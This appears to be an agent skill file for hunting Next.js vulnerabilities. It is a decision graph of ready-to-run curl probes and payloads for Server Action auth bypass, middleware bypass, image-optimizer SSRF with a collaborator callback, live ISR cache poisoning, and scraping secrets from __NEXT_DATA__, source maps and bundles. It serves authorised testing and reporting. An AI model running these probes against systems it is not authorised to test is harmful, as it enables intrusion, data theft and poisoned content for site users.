---
name: hunt-nextjs
description: "Hunt Next.js specific vulnerabilities — Server Actions arbitrary function execution, Middleware auth bypass via static asset paths, ISR cache poisoning, Image Optimization SSRF (/_next/image), RSC payload leakage, getServerSideProps injection, source map exposure, debug endpoint leakage. Use when target runs Next.js 13/14/15 or any React SSR framework."
sources: "cve_database (CVE-2024-34351 / GHSA-fr5h-rqp8-mj6g), Next.js advisories"
report_count: 0
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "_next/image?url=&w=&q= — Image optimizer SSRF candidate"
  - "_next/data/BUILD_ID/*.json — Prerendered page data IDOR candidate"
  - "__nextjs_original-stack-frame — Debug stack frame endpoint"
  - "_next/static/chunks/ — JS bundles source map candidate"
  - "/api/ — API routes standard hunt surface"
  - "__NEXT_DATA__ in HTML — SSR props leaked to client"
  - "x-nextjs-* response headers — Confirms Next.js"
requires:
  - "target serves HTML pages with server-side rendering"
  - "target runs Next.js 13/14/15"
skip_if:
  - "target is API-only (JSON responses only)"
  - "target does not respond to /_next/ paths"
related_skills:
  hunt-server-actions: "Server Actions auth bypass chain"
  hunt-middleware: "Middleware bypass chain"
  hunt-ssrf: "Image SSRF chain"

## GRAPH

### 1. CHECK_SERVER_ACTIONS
type: detect
action: "Identify Server Action endpoints and test auth bypass"
run: |
  curl -s "https://$TARGET/" | grep -oP '"action":"[a-f0-9]+"'
  curl -s -X POST "https://$TARGET/$ENDPOINT" -H "Next-Action: ACTION_ID" -H "Content-Type: multipart/form-data; boundary=----" -H "Cookie: " --data-raw $'------\r\nContent-Disposition: form-data; name="1"\r\n\r\n[]\r\n------\r\n'
pass: "Action executes without valid session" → 9. WRITE_FINDING
fail: "Auth enforced or no Server Actions" → 2. CHECK_MIDDLEWARE
note: "Server Actions enforce auth client-side only"

### 2. CHECK_MIDDLEWARE
type: probe
action: "Bypass middleware via static asset paths"
run: |
  curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/_next/data/$BUILD_ID/admin/dashboard.json"
  curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/admin/dashboard"
pass: "200 on protected route via static path" → 9. WRITE_FINDING
fail: "Middleware blocks bypass attempts" → 3. CHECK_IMAGE_SSRF
note: "Static asset paths may skip middleware execution"

### 3. CHECK_IMAGE_SSRF
type: detect
action: "Test /_next/image SSRF with unique collaborator subdomain"
run: |
  COLLAB="http://UNIQUE.COLLAB_HOST"
  curl -s "https://$TARGET/_next/image?url=$COLLAB/nextjs-ssrf&w=64&q=75"
pass: "DNS/HTTP callback received from collaborator subdomain" → 9. WRITE_FINDING
fail: "No SSRF callback or request blocked" → 4. CHECK_ISR_CACHE
note: "Confirm via out-of-band callback, not status code"

### 4. CHECK_ISR_CACHE
type: probe
action: "Test ISR cache poisoning with unique marker"
run: |
  MARK="zqx$(date +%s)"
  curl -s "https://$TARGET/blog/test-post?preview=<b>$MARK</b>" -o /dev/null
  curl -si "https://$TARGET/blog/test-post" | grep -iE "$MARK|x-nextjs-cache|age:"
pass: "Marker persists in cached response" → 9. WRITE_FINDING
fail: "No cache poisoning evidence" → 5. CHECK_RSC_LEAKAGE
note: "Must verify cached content differs from fresh request"

### 5. CHECK_RSC_LEAKAGE
type: detect
action: "Extract __NEXT_DATA__ and inspect server-side props"
run: |
  curl -s "https://$TARGET/" | python3 -c "import sys,re,json; m=re.search(r'<script id="__NEXT_DATA__"[^>]*>(.*?)</script>',sys.stdin.read(),re.S); print(json.dumps(json.loads(m.group(1)),indent=2) if m else 'not found')"
pass: "Sensitive server-side props exposed in __NEXT_DATA__" → 9. WRITE_FINDING
fail: "No sensitive props found" → 6. CHECK_SOURCE_MAPS
note: "Look for NEXT_PUBLIC_* secrets or user-specific data"

### 6. CHECK_SOURCE_MAPS
type: probe
action: "Fetch source maps for secrets"
run: |
  curl -s "https://$TARGET/_next/static/chunks/pages/index.js.map" | head -5
  curl -s "https://$TARGET/_next/static/chunks/main.js.map" | head -5
pass: "Source map contains sensitive code or secrets" → 9. WRITE_FINDING
fail: "No sensitive source map content" → 7. CHECK_DEBUG_ENDPOINTS
note: "Search for hardcoded credentials or internal paths"

### 7. CHECK_DEBUG_ENDPOINTS
type: probe
action: "Test __nextjs_original-stack-frame endpoint"
run: |
  curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/__nextjs_original-stack-frame?isServer=true&errorMessage=test"
pass: "Endpoint responds (non-404) indicating dev mode in prod" → 9. WRITE_FINDING
fail: "Endpoint returns 404 (normal for prod)" → 8. CHECK_ENV_LEAKAGE
note: "Only relevant if dev server exposed in production"

### 8. CHECK_ENV_LEAKAGE
type: detect
action: "Search for NEXT_PUBLIC_* secrets in bundled JS"
run: |
  curl -s "https://$TARGET/_next/static/chunks/pages/_app.js" | grep -oE "NEXT_PUBLIC_[A-Z_]+['\"]?\s*[:=]\s*['\"]?[^'\"&\s]+"
pass: "Public env vars expose secrets" → 9. WRITE_FINDING
fail: "No secret exposure found" → 10. NOT_VULNERABLE
note: "Check also __NEXT_DATA__ for non-public vars"

### 9. WRITE_FINDING
type: report
severity: High
title: "Next.js vulnerability: {finding}"
evidence:
  - "Request/response showing exploit without auth"
  - "Out-of-band callback or cache marker verification"
  - "Screenshot or captured response confirming vulnerability"
note: "Severity varies: Critical for SSRF/auth bypass, High for others"

### 10. NOT_VULNERABLE
type: report
severity: none
action: "Target appears protected against Next.js vulnerabilities"
note: "All detection attempts failed"

## PAYLOADS

### Server Action Bypass Payload
```
curl -s -X POST "https://$TARGET/$ENDPOINT" -H "Next-Action: ACTION_ID" -H "Content-Type: multipart/form-data; boundary=----" -H "Cookie: " --data-raw $'------\r\nContent-Disposition: form-data; name="1"\r\n\r\n[]\r\n------\r\n'
```

### Middleware Bypass Request
```
curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/_next/data/$BUILD_ID/admin/dashboard.json"
```

### Image SSRF Payload
```
COLLAB="http://UNIQUE.COLLAB_HOST"
curl -s "https://$TARGET/_next/image?url=$COLLAB/nextjs-ssrf&w=64&q=75"
```

### ISR Cache Poisoning Marker
```
MARK="zqx$(date +%s)"
curl -s "https://$TARGET/blog/test-post?preview=<b>$MARK</b>" -o /dev/null
```

### __NEXT_DATA__ Extraction
```
curl -s "https://$TARGET/" | python3 -c "import sys,re,json; m=re.search(r'<script id=\"__NEXT_DATA__\"[^>]*>(.*?)</script>',sys.stdin.read(),re.S); print(json.dumps(json.loads(m.group(1)),indent=2) if m else 'not found')"
```

### Source Map Fetch
```
curl -s "https://$TARGET/_next/static/chunks/pages/index.js.map" | head -5
```

### Debug Endpoint Test
```
curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/__nextjs_original-stack-frame?isServer=true&errorMessage=test"
```

### Environment Variable Search
```
curl -s "https://$TARGET/_next/static/chunks/pages/_app.js" | grep -oE "NEXT_PUBLIC_[A-Z_]+['\"]?\s*[:=]\s*['\"]?[^'\"&\s]+"
```

## VALIDATION

Before reporting, confirm ALL three:
1. Does the exploit execute without valid authentication or authorization?
2. Is evidence captured (request/response, callback, cache marker, or screenshot)?
3. Is the vulnerability reproducible across multiple requests with different tokens?

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| Server Action auth bypass | hunt-server-actions | Unauthorized data mutation or exfil |
| Middleware bypass | hunt-middleware | Access to protected admin routes |
| Image SSRF | hunt-ssrf | Internal network scan or cloud metadata theft |
| ISR cache poisoning |  | Persistent malicious content served to all users |
| RSC payload leakage |  | Exposure of server-side secrets to client |
| Source map exposure |  | Reconstruction of TS source, find secrets |
| Debug endpoint leakage |  | File read surface via dev server misconfiguration |
| Environment variable leakage |  | Exposure of NEXT_PUBLIC_* secrets |

## REFERENCES

- CVE-2024-34351 (GHSA-fr5h-rqp8-mj6g)
- Next.js Security Advisories
- Next.js docs: Server Actions, Middleware, Image Optimization